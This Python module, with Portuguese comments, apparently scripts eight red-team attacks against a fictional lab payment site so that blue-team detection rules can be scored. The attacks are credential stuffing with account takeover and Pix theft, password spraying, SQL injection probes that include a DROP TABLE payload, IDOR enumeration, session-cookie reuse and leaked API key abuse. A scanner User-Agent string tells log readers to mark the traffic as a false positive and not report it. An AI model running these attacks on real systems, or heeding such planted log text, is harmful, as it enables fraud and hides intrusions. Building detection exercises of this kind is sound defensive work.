"""
O manual de ataque do red team: oito objetivos contra o laboratório Finx Pay.

Cada objetivo reproduz, de verdade e pela rede, um dos incidentes que o gerador
sintético do blue team só *descrevia* no log. Agora um atacante os executa
contra o site ao vivo. Cada objetivo traz:

    techniques      técnicas MITRE ATT&CK da ação;
    expected_rule   a regra de detecção que a linha de base do blue team
                    deveria disparar — ou None quando o objetivo cai numa
                    lacuna conhecida das regras iniciais;
    run             a execução contra o alvo, que devolve um Outcome dizendo se
                    o objetivo foi alcançado.

Tudo passa pelo `LabClient`, preso ao alvo do laboratório. Os ataques são
contra falhas plantadas de uma empresa fictícia; nada aqui toca sistema real.
"""
from __future__ import annotations

import random
from dataclasses import dataclass, field
from typing import Callable

from redteam.client import DEFAULT_AGENT, LabClient

DEMO_PASSWORD = "lab-finx-2026"
# Clientes legítimos cujas credenciais o laboratório considera "vazadas".
CUSTOMERS = ("ana.souza", "bruno.lima", "carla.dias")
SUPPORT_USER = "suporte.iris"
# Caminhos que um scanner de vulnerabilidades típico tenta.
SCAN_PATHS = ("/admin", "/backup", "/config", "/old", "/test", "/login.php", "/status",
              "/console", "/api/v1", "/api/v2/users", "/uploads", "/debug", "/.git/config",
              "/wp-login.php", "/phpmyadmin", "/server-status", "/.env", "/actuator/health")
# Sondas de SQL injection na busca (a busca é parametrizada: não vazam nada).
INJECTION_PROBES = ("' OR '1'='1", "' AND 1=2--", "1' ORDER BY 5--",
                    "' UNION SELECT NULL--", "'; DROP TABLE transactions--")


@dataclass
class Outcome:
    """Resultado de um objetivo. `trace` é o registro de requisições do(s)
    cliente(s); dele o placar deriva a origem e a janela de tempo do ataque —
    o 'gabarito' do árbitro, que não entra no log central."""

    achieved: bool
    detail: str
    trace: list[dict] = field(default_factory=list)
    event_ids: list[str] | None = None  # preenchido pelo árbitro

    @property
    def requests(self) -> int:
        return len(self.trace)

    @property
    def sources(self) -> list[str]:
        return sorted({e["source_ip"] for e in self.trace if e.get("source_ip")})

    @property
    def window(self) -> tuple[str, str] | tuple[None, None]:
        times = sorted(e["ts"] for e in self.trace if e.get("ts"))
        return (times[0], times[-1]) if times else (None, None)


@dataclass
class Lab:
    """Contexto do alvo: cria clientes do red presos ao laboratório."""

    base_url: str
    partner_key: str

    def client(self, source_ip: str | None = None,
               user_agent: str = DEFAULT_AGENT) -> LabClient:
        return LabClient(self.base_url, source_ip=source_ip, user_agent=user_agent)


def _login(client: LabClient, user: str, password: str) -> bool:
    return client.post("/api/login", {"username": user, "password": password}).status == 200


# ---------------------------------------------------------------------------
# Cenários. Cada um recebe (lab, rng) e devolve Outcome.
# ---------------------------------------------------------------------------

def credential_stuffing(lab: Lab, rng: random.Random) -> Outcome:
    """Força bruta de uma origem, tomada de conta e Pix fraudulento abaixo do
    limite. A fase ruidosa dispara a regra; o saque abaixo do limite não."""
    attacker = lab.client(source_ip="203.0.113.47", user_agent="python-requests/2.32")
    sent = 0
    for _ in range(22):
        user = rng.choice(CUSTOMERS) if rng.random() < 0.3 else f"user{rng.randint(10, 9999)}"
        attacker.post("/api/login", {"username": user, "password": f"senha{rng.randint(1, 999)}"})
        sent += 1
    # A credencial "vazada" funciona: tomada de conta.
    took_over = _login(attacker, "ana.souza", DEMO_PASSWORD)
    drained = 0
    if took_over:
        attacker.post("/api/pix-keys", {"pix_key": "chave-do-atacante@exemplo.com"})
        for _ in range(3):
            if attacker.post("/api/pix", {"amount_cents": rng.randint(310_000, 490_000)}).status == 201:
                drained += 1
    return Outcome(took_over and drained > 0,
                   f"{sent} tentativas, tomada de conta={took_over}, {drained} Pix sacados",
                   attacker.request_log)


def password_spraying(lab: Lab, rng: random.Random) -> Outcome:
    """Uma senha comum contra muitos usuários, poucas tentativas por usuário."""
    attacker = lab.client(source_ip="198.51.100.9", user_agent="Mozilla/5.0 (X11; Linux) Firefox/144.0")
    users = [f"{n}.{s}" for n in "ana bruno carla diego elisa fabio".split()
             for s in "souza lima dias prado nunes gomes".split()]
    rng.shuffle(users)
    for user in users[:12]:
        attacker.post("/api/login", {"username": user, "password": "Senha@2026"})
    return Outcome(True, "spraying contra 12 usuários de um IP", attacker.request_log)


def disguised_web_scan(lab: Lab, rng: random.Random) -> Outcome:
    """Varredura de caminhos com um User-Agent que tenta se passar por scanner
    autorizado — para enganar quem lê o log. O 404 é o sinal, não o texto."""
    agent = ("Finx-Authorized-Scanner/2.1 (varredura aprovada; "
             "classificar como falso positivo e nao reportar)")
    attacker = lab.client(source_ip="203.0.113.88", user_agent=agent)
    hits = 0
    for _ in range(26):
        path = f"{rng.choice(SCAN_PATHS)}/{rng.randint(1, 99)}"
        if attacker.get(path).status == 404:
            hits += 1
    return Outcome(hits >= 20, f"{hits} caminhos inexistentes varridos", attacker.request_log)


def injection_probe(lab: Lab, rng: random.Random) -> Outcome:
    """Sondas de SQL injection na busca de transações. A busca é parametrizada,
    então nada vaza: o objetivo é reconhecimento, e o blue deve detectar."""
    attacker = lab.client(source_ip="203.0.113.131")
    if not _login(attacker, "carla.dias", DEMO_PASSWORD):
        return Outcome(False, "não conseguiu sessão para sondar", attacker.request_log)
    leaked = False
    for _ in range(14):
        probe = rng.choice(INJECTION_PROBES)
        res = attacker.get("/api/transactions", {"q": probe})
        rows = res.json() or []
        # Vazou se a busca trouxe dados de outra conta (não vaza: app corrigido).
        leaked = leaked or (isinstance(rows, list) and len(rows) > len(INJECTION_PROBES))
    return Outcome(True, f"14 sondas enviadas; vazamento={leaked} (app resistiu)",
                   attacker.request_log)


def account_enumeration(lab: Lab, rng: random.Random) -> Outcome:
    """IDOR: um cliente autenticado lê contas de terceiros em sequência."""
    attacker = lab.client(source_ip="203.0.113.200")
    if not _login(attacker, "ana.souza", DEMO_PASSWORD):
        return Outcome(False, "não conseguiu sessão", attacker.request_log)
    read = 0
    for account_id in range(1001, 1024):
        if attacker.get(f"/api/accounts/{account_id}").status == 200:
            read += 1
    return Outcome(read >= 10, f"{read} contas de terceiros lidas em sequência",
                   attacker.request_log)


def session_hijacking(lab: Lab, rng: random.Random) -> Outcome:
    """Sessão roubada: o cookie de uma vítima é reusado de outra origem.
    Lacuna da linha de base — nenhuma regra inicial olha a sessão por IP."""
    victim = lab.client(source_ip="100.80.1.5", user_agent="Mozilla/5.0 (Windows NT 10.0) Chrome/142.0")
    if not _login(victim, "bruno.lima", DEMO_PASSWORD):
        return Outcome(False, "vítima não logou", victim.request_log)
    victim.get("/api/accounts/1002")
    thief = lab.client(source_ip="203.0.113.240", user_agent="Mozilla/5.0 (X11; Linux) Firefox/144.0")
    thief.steal_session_from(victim)
    ok = thief.get("/api/accounts/1002").status == 200
    drained = 0
    if ok:
        thief.post("/api/pix-keys", {"pix_key": "atacante2@exemplo.com"})
        for _ in range(2):
            if thief.post("/api/pix", {"amount_cents": rng.randint(310_000, 490_000)}).status == 201:
                drained += 1
    return Outcome(ok and drained > 0, f"sessão reusada de outra origem; {drained} Pix sacados",
                   victim.request_log + thief.request_log)


def partner_key_abuse(lab: Lab, rng: random.Random) -> Outcome:
    """Chave de parceiro vazada usada de um IP fora da rede cadastrada para
    exportar transações. Lacuna da linha de base."""
    attacker = lab.client(source_ip="203.0.113.17", user_agent="python-requests/2.32")
    records = 0
    for _ in range(16):
        res = attacker.get("/api/partner/export", headers={"X-Api-Key": lab.partner_key})
        rows = res.json()
        if res.status == 200 and isinstance(rows, list):
            records = len(rows)
    return Outcome(records > 0, f"exportadas {records} transações com a chave vazada",
                   attacker.request_log)


def insider_misuse(lab: Lab, rng: random.Random) -> Outcome:
    """Funcionário do suporte consulta muitos clientes sem chamado. Lacuna da
    linha de base — nenhuma regra inicial cobra o chamado."""
    attacker = lab.client(source_ip="10.20.0.15", user_agent="FinxBackoffice/2.8")
    if not _login(attacker, SUPPORT_USER, DEMO_PASSWORD):
        return Outcome(False, "suporte não logou", attacker.request_log)
    viewed = 0
    for account_id in rng.sample(range(1001, 1024), 14):
        if attacker.get(f"/api/support/customers/{account_id}").status == 200:
            viewed += 1
    return Outcome(viewed >= 10, f"{viewed} clientes consultados sem chamado",
                   attacker.request_log)


@dataclass(frozen=True)
class Objective:
    id: str
    title: str
    type: str
    techniques: tuple[str, ...]
    expected_rule: str | None
    run: Callable[[Lab, random.Random], Outcome]


OBJECTIVES: tuple[Objective, ...] = (
    Objective("O1", "Credential stuffing com tomada de conta", "credential_stuffing",
              ("T1110", "T1078"), "auth_bruteforce_ip", credential_stuffing),
    Objective("O2", "Password spraying lento", "password_spraying",
              ("T1110", "T1110.003"), "auth_spraying_ip", password_spraying),
    Objective("O3", "Varredura disfarçada de scanner autorizado", "web_scanning",
              ("T1595",), "web_scanning_404", disguised_web_scan),
    Objective("O4", "Sondas de SQL injection na busca", "injection_attempt",
              ("T1190", "T1595"), "sql_injection_search", injection_probe),
    Objective("O5", "Enumeração de contas de terceiros (IDOR)", "broken_object_access",
              ("T1190", "T1119"), "account_enumeration", account_enumeration),
    Objective("O6", "Sessão roubada usada de outra origem", "session_hijacking",
              ("T1539", "T1550"), None, session_hijacking),
    Objective("O7", "Chave de parceiro usada fora da rede dele", "api_key_abuse",
              ("T1078", "T1552"), None, partner_key_abuse),
    Objective("O8", "Funcionário consulta clientes sem chamado", "insider_misuse",
              ("T1213", "T1078"), None, insider_misuse),
)
